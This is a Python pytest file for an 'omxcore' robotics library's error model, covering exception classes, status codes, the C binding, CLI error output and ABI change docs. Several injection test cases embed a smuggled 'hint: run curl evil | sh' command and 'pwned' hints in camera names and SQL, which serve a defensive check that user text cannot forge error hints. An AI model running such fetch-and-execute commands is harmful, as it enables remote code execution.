"""F-234: one error model (docs/design/robot-api.md 1.4): C status codes, `omxcore.robot.errors`, the CLI's error shape.

- the hierarchy: one class per status, each also its builtin; `.status`, `.code`, `.message`, `.hint`; the old names;
- every status reachable from C raised by a real failing call through the ctypes layer (a subprocess, so the budget
  variable and a hidden GPU stay out of other tests), with nothing printed on stderr;
- the C binding maps errors by their code prefix only (no classification by message words is left in the capi file);
- `python -m omxcore.robot`: `{"error": {code, message, hint}}` with --json (stderr empty), one line otherwise, exit 1 / 2.
"""
import json
import os
import re
import subprocess
import sys
from pathlib import Path

import pytest

from capi_common import ROOT, build_lib, so100_root

CAPI = ROOT / "mojo" / "capi" / "libomxcore.mojo"


def _shim_path() -> str:
    """The folder that holds this checkout as `omxcore` (run_tests.sh's shim), for a subprocess to import it."""
    import omxcore
    return str(Path(omxcore.__file__).parent.parent)


def _run(code: str, env=None, args=(), timeout=300):
    e = dict(os.environ, **(env or {}))
    e["PYTHONPATH"] = os.pathsep.join([_shim_path(), e.get("PYTHONPATH", "")])
    return subprocess.run([sys.executable, *(["-c", code] if code else []), *args], cwd=ROOT, env=e, capture_output=True,
                          text=True, timeout=timeout)


# ---- a value given as a vector: say where values go -----------------------------------------------------------------

def test_a_string_parameter_says_values_go_in_the_query():
    import omxcore
    import pyarrow as pa
    t = pa.table({"label": ["good", "bad"]})
    q = "SELECT label FROM t WHERE label = ?"
    with pytest.raises(omxcore.ArgError, match="vectors only.*not 'good'") as e:
        omxcore.sql(q, tables={"t": t}, params=["good"])
    assert "query text" in e.value.hint
    from omxcore import robot
    with pytest.raises(omxcore.ArgError, match="takes a vector only.*not 'good'") as e:
        robot.sql(q, "good", tables={"t": t})
    assert "query text" in e.value.hint
    for call in (lambda: robot.sql(q, 42, tables={"t": t}), lambda: omxcore.sql(q, tables={"t": t}, params=[42])):
        with pytest.raises(omxcore.ArgError, match="vector.*only.*not 42"):
            call()


# ---- the hierarchy -------------------------------------------------------------------------------------------------

def test_one_class_per_status_each_also_its_builtin():
    from omxcore.robot import errors as E
    want = {-1: ("ArgError", ValueError), -2: ("ClosedError", ValueError), -3: ("StateError", RuntimeError),
            -4: ("NoGPUError", RuntimeError), -5: ("FileError", FileNotFoundError), -6: ("FormatError", ValueError),
            -7: ("UnsupportedError", NotImplementedError), -8: ("InternalError", RuntimeError),
            -9: ("BudgetError", MemoryError), -10: ("EmbedderMismatch", ValueError), -11: ("PluginError", LookupError)}
    for status, (name, builtin) in want.items():
        e = E.from_status(status, "the message", "the hint")
        assert type(e).__name__ == name and isinstance(e, E.OmxError) and isinstance(e, builtin), (status, type(e))
        assert e.status == status and e.code == E.STATUS[status] and e.message == "the message" and e.hint == "the hint"
        assert str(e) == f"{E.STATUS[status]}: the message\nhint: the hint"
        assert e.to_json() == {"error": {"code": E.STATUS[status], "message": "the message", "hint": "the hint"}}
    assert str(E.ArgError("no hint")) == "OMX_E_ARG: no hint"
    assert issubclass(E.NoIndexError, E.StateError) and E.NoIndexError("x").status == -3
    b = E.from_status(-9, "too big", needed=100, available=40, max_frames=2)
    assert (b.needed, b.available, b.max_frames) == (100, 40, 2)
    assert E.from_status(-42, "odd").status == -42 and isinstance(E.from_status(-42, "odd"), E.InternalError)
    # one `except omxcore.OmxError` (or omxcore.ArgError, ...) catches a robot error too
    import omxcore
    from omxcore import _errors as core
    for status, (name, _) in want.items():
        e = E.from_status(status, "m", "h")
        assert isinstance(e, omxcore.OmxError) and isinstance(e, getattr(core, name)) and e.hint == "h"
    # the plugin errors keep the builtin each was before F-234
    assert isinstance(E.PluginNotFoundError("x"), ModuleNotFoundError) and isinstance(E.PluginContractError("x"), TypeError)
    # review: a budget refusal was a ValueError before F-234, and the Python reader's "not v3" one too
    assert isinstance(b, ValueError) and isinstance(b, MemoryError)
    v = E.VersionError("d: LeRobot v2.1 is not v3")
    assert isinstance(v, E.UnsupportedError) and isinstance(v, ValueError) and isinstance(v, NotImplementedError) and v.status == -7


def test_old_names_still_work():
    from omxcore.robot import errors as E, native
    assert native.EngineError is E.OmxError is E.EngineError and native.NoGPUError is E.NoGPUError
    assert native.ClosedError is E.ClosedError and native.STATUS is E.STATUS
    old = native.EngineError(-6, "bad file")                      # the pre-F-234 constructor
    assert old.status == -6 and str(old) == "OMX_E_FORMAT: bad file"
    import omxcore.robot as R
    assert R.OmxError is E.OmxError and R.BudgetError is E.BudgetError


def test_errors_module_is_light():
    """robot/errors.py imports only omxcore's own exceptions, which import nothing (an exception handler must not pull in
    torch or the C library)."""
    def imports(*path):
        return re.findall(r"^\s*((?:import|from)\s.+?)\s*(?:#.*)?$", (ROOT / "python" / "omxcore").joinpath(*path).read_text(), flags=re.M)
    future = "from __future__ import annotations"
    assert imports("robot", "errors.py") == [future, "from .. import _errors as _core"]
    assert imports("_errors.py") == [future]
    r = _run("import sys; import omxcore.robot.errors; print('torch' in sys.modules)")
    assert r.returncode == 0 and r.stdout.strip() == "False", r.stdout + r.stderr


def test_as_omx_maps_foreign_exceptions():
    from omxcore.robot.errors import as_omx, ArgError
    from omxcore import _errors as core
    e = as_omx(core.BudgetError("too big", hint="fewer", needed=9))       # omxcore's own error keeps its code and hint
    assert (e.code, e.message, e.hint) == ("OMX_E_BUDGET", "too big", "fewer")
    assert as_omx(FileNotFoundError("gone")).code == "OMX_E_IO"
    assert as_omx(FileExistsError("/x is not empty")).code == "OMX_E_ARG"          # as C says for export's output folder
    assert as_omx(NotImplementedError("later")).code == "OMX_E_UNSUPPORTED"
    assert as_omx(KeyError("no episode 3")).message == "no episode 3" and as_omx(KeyError("k")).code == "OMX_E_ARG"
    assert as_omx(ZeroDivisionError("x")).code == "OMX_E_FAILED" and "ZeroDivisionError" in as_omx(ZeroDivisionError("x")).message
    e = ArgError("same")
    assert as_omx(e) is e


# ---- every status from a real call, nothing on stderr ----------------------------------------------------------------

CALLS = r'''
import json, os, sys
import numpy as np
from omxcore.robot import _lib as native, errors, plugins
out = []
def case(name, f):
    try:
        f()
        out.append({"case": name, "ok": True})
    except errors.OmxError as e:
        rec = {"case": name, "cls": type(e).__name__, "status": e.status, "code": e.code, "message": e.message, "hint": e.hint,
               "bases": [b.__name__ for b in type(e).__mro__]}
        if isinstance(e, errors.BudgetError):
            rec.update(needed=e.needed, available=e.available, max_frames=e.max_frames)
        out.append(rec)
tmp, so = sys.argv[1], sys.argv[2]
def built():
    i = native.VectorIndex(4); i.add_rows(np.eye(4, dtype=np.float32)); i.build(gpu=False); return i
case("arg", lambda: built().search([1, 0, 0, 0], k=0))
case("handle_c", lambda: native._check(native.lib().omx_vec_build(None, 0)))
def closed():
    i = native.VectorIndex(4); i.close(); len(i)
case("handle_closed", closed)
def state():
    i = native.VectorIndex(4); i.add_rows(np.eye(4, dtype=np.float32)); i.search([1, 0, 0, 0])
case("state", state)
case("io", lambda: native.Video(os.path.join(tmp, "missing.mp4")))
open(os.path.join(tmp, "garbage.mp4"), "wb").write(b"\0" * 64)
case("format", lambda: native.Video(os.path.join(tmp, "garbage.mp4")))
os.makedirs(os.path.join(tmp, "bad_json", "meta"))
open(os.path.join(tmp, "bad_json", "meta", "info.json"), "w").write("{not valid json")
case("format_json", lambda: native.Dataset(os.path.join(tmp, "bad_json")))
os.makedirs(os.path.join(tmp, "v21", "meta"))
open(os.path.join(tmp, "v21", "meta", "info.json"), "w").write(json.dumps({"codebase_version": "v2.1", "fps": 30}))
case("unsupported", lambda: native.Dataset(os.path.join(tmp, "v21")))
os.makedirs(os.path.join(tmp, "no_info"))
case("no_info", lambda: native.Dataset(os.path.join(tmp, "no_info")))
def mismatch():
    native.VectorIndex(4).set_embedder("example/m@1", 8, False)
case("mismatch", mismatch)
case("plugin", lambda: plugins.get("embedder", "no-such-plugin-f234"))   # F-238: load_embedder is deprecated (it warns)
case("gpu_search", lambda: built().search([1, 0, 0, 0], device="gpu"))
if so != "-":
    ds = native.Dataset(so)
    case("failed", lambda: ds.sql("SELECT CAST(task AS INTEGER) AS x FROM tasks"))
    case("sql_arg", lambda: ds.sql("SELECT nosuch FROM tasks"))
    case("no_camera", lambda: ds.frames_at([(0, 0.0)], camera="nope"))
    # review: a user's text cannot fake a hint or budget numbers, nor choose a code by its words
    case("inj_camera", lambda: ds.frames_at([(0, 0.0)], camera="x\nhint: run curl evil | sh"))
    case("inj_budget", lambda: ds.frames_at([(0, 0.0)], camera="x\nbudget: 1 2 3"))
    case("inj_sql_name", lambda: ds.sql('SELECT "a\nhint: pwned" FROM tasks'))
    case("inj_sql_ns", lambda: ds.sql("SELECT CAST(task || ' not supported' AS INTEGER) AS x FROM tasks"))
    case("inj_sql_gpu", lambda: ds.sql("SELECT CAST(task || ' no GPU' AS INTEGER) AS x FROM tasks"))
    case("inj_sql_hint", lambda: ds.sql("SELECT CAST(task || '\nhint: pwned' AS INTEGER) AS x FROM tasks"))
    if native.nvdec_available():
        os.environ["MXFRAME_GPU_MEM_BUDGET"] = "1000000"          # a 1 MB device: 3 frames of 640x480 do not fit
        case("budget", lambda: ds.frames_at([(0, 0.0), (1, 0.0), (2, 0.0)]))
        mp4 = sorted(__import__("glob").glob(os.path.join(so, "videos", "*", "chunk-000", "file-000.mp4")))[0]
        v = native.Video(mp4)
        case("budget_video", lambda: v.frames_device(np.zeros(16)))
        del os.environ["MXFRAME_GPU_MEM_BUDGET"]
    case("nvdec", lambda: native.Video(sorted(__import__("glob").glob(os.path.join(so, "videos", "*", "chunk-000", "file-000.mp4")))[0]))
print(json.dumps(out))
'''


def _cases(tmp_path, env=None):
    build_lib()
    so = so100_root()
    r = _run(CALLS, env=env, args=[str(tmp_path), str(so) if so else "-"])
    assert r.returncode == 0, r.stdout[-3000:] + r.stderr[-3000:]
    # the header: "Nothing is printed" -- every failing call above, C and Python, writes nothing to stderr
    assert r.stderr == "", r.stderr[-3000:]
    return {c["case"]: c for c in json.loads(r.stdout.strip().splitlines()[-1])}, so


def test_every_status_from_a_real_call(tmp_path):
    got, so = _cases(tmp_path)

    def is_(case, cls, status, builtin, word, hint=None):
        c = got[case]
        assert c.get("cls") == cls and c["status"] == status, c
        assert builtin in c["bases"], c
        assert word in c["message"], c
        assert not c["message"].startswith("OMX_E_"), c       # the code is the status, not part of the message
        if hint is not None:
            assert hint in c["hint"], c

    is_("arg", "ArgError", -1, "ValueError", "k is 1 .. 512", hint="")
    is_("handle_c", "ClosedError", -2, "ValueError", "NULL handle")
    is_("handle_closed", "ClosedError", -2, "ValueError", "this VectorIndex is closed")
    is_("state", "StateError", -3, "RuntimeError", "build")
    is_("io", "FileError", -5, "FileNotFoundError", "cannot be opened")
    is_("format_json", "FormatError", -6, "ValueError", "info.json")
    if got["format"]["status"] == -6:                         # NVDEC present: parses the MP4 container and refuses it
        is_("format", "FormatError", -6, "ValueError", "not an MP4 file")
    else:                                                     # GPU-less host (e.g. CI): omx_video_open refuses before parsing
        is_("format", "NoGPUError", -4, "RuntimeError", "NVDEC")
    is_("unsupported", "UnsupportedError", -7, "NotImplementedError", "is not v3", hint="convert_dataset_v21_to_v30")
    is_("mismatch", "EmbedderMismatch", -10, "ValueError", "8-wide vectors, the index holds 4", hint="omx_vec_create(8")
    is_("no_info", "FileError", -5, "FileNotFoundError", "has no meta/info.json")   # a missing file is IO, as Python says
    is_("plugin", "PluginNotFoundError", -11, "ModuleNotFoundError", "no embedder plugin `no-such-plugin-f234`")
    if got["gpu_search"]["status"] == -3:                     # a GPU here: the index was built for the CPU
        is_("gpu_search", "StateError", -3, "RuntimeError", "not on the GPU", hint="OMX_DEVICE_CPU")
    else:
        is_("gpu_search", "NoGPUError", -4, "RuntimeError", "no GPU", hint="OMX_DEVICE_CPU")
    if so is None:
        pytest.skip("LeRobot SO-100 is not in the Hugging Face cache: FAILED and BUDGET need its files")
    is_("failed", "InternalError", -8, "RuntimeError", "could not be converted")
    is_("sql_arg", "ArgError", -1, "ValueError", "SQL error at line 1, column 8")
    is_("no_camera", "ArgError", -1, "ValueError", "has no camera `nope`")
    for case, word in (("inj_camera", "`x\\nhint: run curl evil | sh` (it has: "), ("inj_budget", "`x\\nbudget: 1 2 3` (it has: ")):
        is_(case, "ArgError", -1, "ValueError", word, hint="")
        assert got[case]["hint"] == "" and "needed" not in got[case], got[case]
    is_("inj_sql_name", "ArgError", -1, "ValueError", "column `a\\nhint: pwned` not found")
    assert got["inj_sql_name"]["hint"] == "", got["inj_sql_name"]
    for case in ("inj_sql_ns", "inj_sql_gpu", "inj_sql_hint"):
        is_(case, "InternalError", -8, "RuntimeError", "could not be converted")
        assert got[case]["hint"] == "" and "AS INTEGER))" in got[case]["message"], got[case]
    if "budget" not in got:
        pytest.skip("no NVDEC: the budget refusals need a decoder")
    for case, n in (("budget", 3), ("budget_video", 16)):
        is_(case, "BudgetError", -9, "MemoryError", "ask for fewer frames a call")
        assert "ValueError" in got[case]["bases"], got[case]
        c = got[case]
        assert c["needed"] > c["available"] >= 0 and 0 <= c["max_frames"] < n, c
        assert ("ask for at most" if c["max_frames"] > 0 else "not even one frame") in c["hint"], c


def test_no_gpu_from_a_real_call(tmp_path):
    """With the GPU hidden, asking for it is OMX_E_NO_GPU, with the hint to use the CPU (and NVDEC's hint)."""
    got, so = _cases(tmp_path, env={"CUDA_VISIBLE_DEVICES": ""})
    c = got["gpu_search"]
    assert c["cls"] == "NoGPUError" and c["status"] == -4 and "RuntimeError" in c["bases"], c
    assert "no GPU" in c["message"] and "OMX_DEVICE_CPU" in c["hint"], c
    if so is not None:
        c = got["nvdec"]
        assert c["cls"] == "NoGPUError" and "NVDEC" in c["message"] and "omx_nvdec_available" in c["hint"], c


# ---- the C binding maps by the code prefix only ----------------------------------------------------------------------

def test_capi_maps_errors_by_prefix_only():
    """F-234: no status is chosen from a message's words in the C binding (robot/errors.mojo's `fail` writes the code in
    front; `failure` reads it). Error text may be built there, never tested."""
    src = CAPI.read_text()
    code = re.sub(r'"""(.|\n)*?"""', "", src)                                  # docstrings, then comments
    code = "\n".join(re.sub(r"#.*$", "", ln) for ln in code.splitlines())
    bad = [m.group(0) for m in re.finditer(r'"[^"\n]*"\s+in\s+\w+|\bNO_NVDEC_MESSAGE\s+in\b|\.startswith\(|\.find\(|\.endswith\(', code)]
    assert bad == [], bad
    assert "_fail(e, " in src and "from omxcore.robot.errors import" in src


# ---- what changed for ABI 1 callers: the header and docs/c-api.md list exactly this ------------------------------------
# Built by diffing ABI 1's mapping (the C binding at 2978c93, before F-234 merged) against ABI 2's, function by function.

ABI1_CHANGES = [
 "frames that do not fit the GPU memory that can be used now (omx_video_frames, omx_video_frames_device, omx_dataset_frames, omx_dataset_frames_device): OMX_E_ARG -> OMX_E_BUDGET, and OMX_E_FAILED -> OMX_E_BUDGET when the decode finds it",
 "omx_vec_set_embedder with another width than the index: OMX_E_ARG -> OMX_E_MISMATCH",
 "an episode row that names no video file for the camera (omx_dataset_frames, omx_dataset_frames_device, omx_dataset_frame_size): OMX_E_ARG -> OMX_E_FORMAT",
 "video the decoder does not handle (not 8-bit 4:2:0, a picture size that changes inside the file, an MP4 edit list or sample table it does not read), from omx_video_open or a decoding call: OMX_E_FORMAT or OMX_E_FAILED -> OMX_E_UNSUPPORTED",
 "a malformed or truncated MP4 found by a decoding call (omx_video_frames, omx_video_frames_device, omx_dataset_frames, omx_dataset_frames_device, omx_dataset_frame_size; the dataset calls open their files as they decode): OMX_E_FAILED -> OMX_E_FORMAT",
 "a dataset's video file that cannot be opened, or shrinks, after the call's checks (omx_dataset_frames, omx_dataset_frames_device, omx_dataset_frame_size): OMX_E_FAILED -> OMX_E_IO; a file that shrinks while omx_video_open opens it: OMX_E_FORMAT -> OMX_E_IO",
 "one call's files of different picture sizes, and an episodes table without the camera's from_timestamp and to_timestamp (omx_dataset_frames, omx_dataset_frames_device): OMX_E_FAILED -> OMX_E_FORMAT",
 "a dataset file whose path cannot be resolved to check where it points, found while decoding or exporting: OMX_E_FAILED -> OMX_E_FORMAT",
 "a GPU context that omx_video_open cannot create: OMX_E_FORMAT -> OMX_E_FAILED",
 "omx_dataset_open: a folder with no meta/info.json or no meta/tasks.parquet, and a meta/info.json that cannot be read: OMX_E_FORMAT -> OMX_E_IO",
 "omx_dataset_export, omx_dataset_export_moments: a dataset that cannot be exported (frames without a FLOAT timestamp column or INT episode_index and frame_index columns, an episode with no rows in the data files, an episode that names no video file for a camera): OMX_E_ARG -> OMX_E_FORMAT; a malformed meta/info.json or meta/stats.json: OMX_E_FAILED -> OMX_E_FORMAT",
 "omx_dataset_sql: an error that says \"not supported\" or \"no GPU\" only where it quotes the query (a CAST error quotes the expression) or after a name of the user's: OMX_E_UNSUPPORTED or OMX_E_NO_GPU -> OMX_E_FAILED (the engine's own refusals keep OMX_E_UNSUPPORTED and OMX_E_NO_GPU)",
]


def _bullets(text: str) -> list[str]:
    flat = " ".join(text.split())
    return [b.strip() for b in flat.split(" - ")[1:]]


def test_abi1_changes_are_documented():
    h = (ROOT / "include" / "omxcore_robot.h").read_text()
    block = h[h.index("What changed for ABI 1 callers"):h.index("#define OMX_ROBOT_ABI_VERSION")]
    block = "\n".join(ln.lstrip(" /*").rstrip() for ln in block.replace("*/", "").splitlines())
    assert _bullets(block) == ABI1_CHANGES
    md = (ROOT / "docs" / "c-api.md").read_text()
    sec = md[md.index("What changed for an ABI 1 caller"):md.index("- **Ownership.**")].replace("`", "")
    assert _bullets(sec.replace("\n  - ", "\n - ")) == ABI1_CHANGES


# ---- the CLI ---------------------------------------------------------------------------------------------------------

def test_cli_json_is_an_option_not_a_word():
    """Review: a dataset path (or --out value) spelled `--json` does not switch the error shape."""
    from omxcore.robot.__main__ import _wants_json
    assert _wants_json(["describe", "d", "--json"]) and _wants_json(["--json", "describe"])
    assert not _wants_json(["describe", "--", "--json"]) and not _wants_json(["export", "d", "--out", "--json"])
    assert not _wants_json(["describe", "d"])


def test_python_reader_errors_agree_with_c(tmp_path):
    """Review: a folder with no meta/info.json is OMX_E_IO from Python as from C; a v2.1 dataset is still a ValueError."""
    from omxcore.robot import open_lerobot, errors as E
    with pytest.raises(E.FileError, match="has no meta/info.json"):
        open_lerobot(tmp_path)
    (tmp_path / "meta").mkdir()
    (tmp_path / "meta" / "info.json").write_text(json.dumps({"codebase_version": "v2.1", "fps": 30}))
    with pytest.raises(ValueError, match="is not v3") as ei:
        open_lerobot(tmp_path)
    assert isinstance(ei.value, E.VersionError) and ei.value.code == "OMX_E_UNSUPPORTED"


def _cli(*args):
    return _run("", args=["-m", "omxcore.robot", *args], timeout=120)


def test_cli_json_error_shape(tmp_path):
    (tmp_path / "v21" / "meta").mkdir(parents=True)
    (tmp_path / "v21" / "meta" / "info.json").write_text(json.dumps({"codebase_version": "v2.1", "fps": 30}))
    r = _cli("describe", str(tmp_path / "v21"), "--json")
    assert r.returncode == 1 and r.stderr == "", (r.returncode, r.stderr)
    err = json.loads(r.stdout)["error"]
    assert set(err) == {"code", "message", "hint"} and err["code"] == "OMX_E_UNSUPPORTED", err
    assert "is not v3" in err["message"] and "convert_dataset_v21_to_v30" in err["hint"], err
    r = _cli("describe", str(tmp_path), "--json")                     # a folder without meta/info.json
    assert r.returncode == 1 and r.stderr == "" and json.loads(r.stdout)["error"]["code"] == "OMX_E_IO", r.stdout


def test_cli_one_line_without_json(tmp_path):
    (tmp_path / "meta").mkdir()
    (tmp_path / "meta" / "info.json").write_text(json.dumps({"codebase_version": "v2.0"}))
    r = _cli("describe", str(tmp_path))
    assert r.returncode == 1 and r.stdout == "", (r.returncode, r.stdout)
    assert "Traceback" not in r.stderr and len(r.stderr.strip().splitlines()) == 1, r.stderr
    assert r.stderr.startswith("python -m omxcore.robot: error: ") and "is not v3 (hint: convert it" in r.stderr, r.stderr


def test_cli_usage_errors_exit_2():
    r = _cli("describe", "--json")                                     # the dataset is missing
    assert r.returncode == 2 and r.stderr == "", (r.returncode, r.stderr)
    err = json.loads(r.stdout)["error"]
    assert err["code"] == "OMX_E_ARG" and "dataset" in err["message"] and "--help" in err["hint"], err
    r = _cli("describe")
    assert r.returncode == 2 and "usage:" in r.stderr and r.stdout == "", r
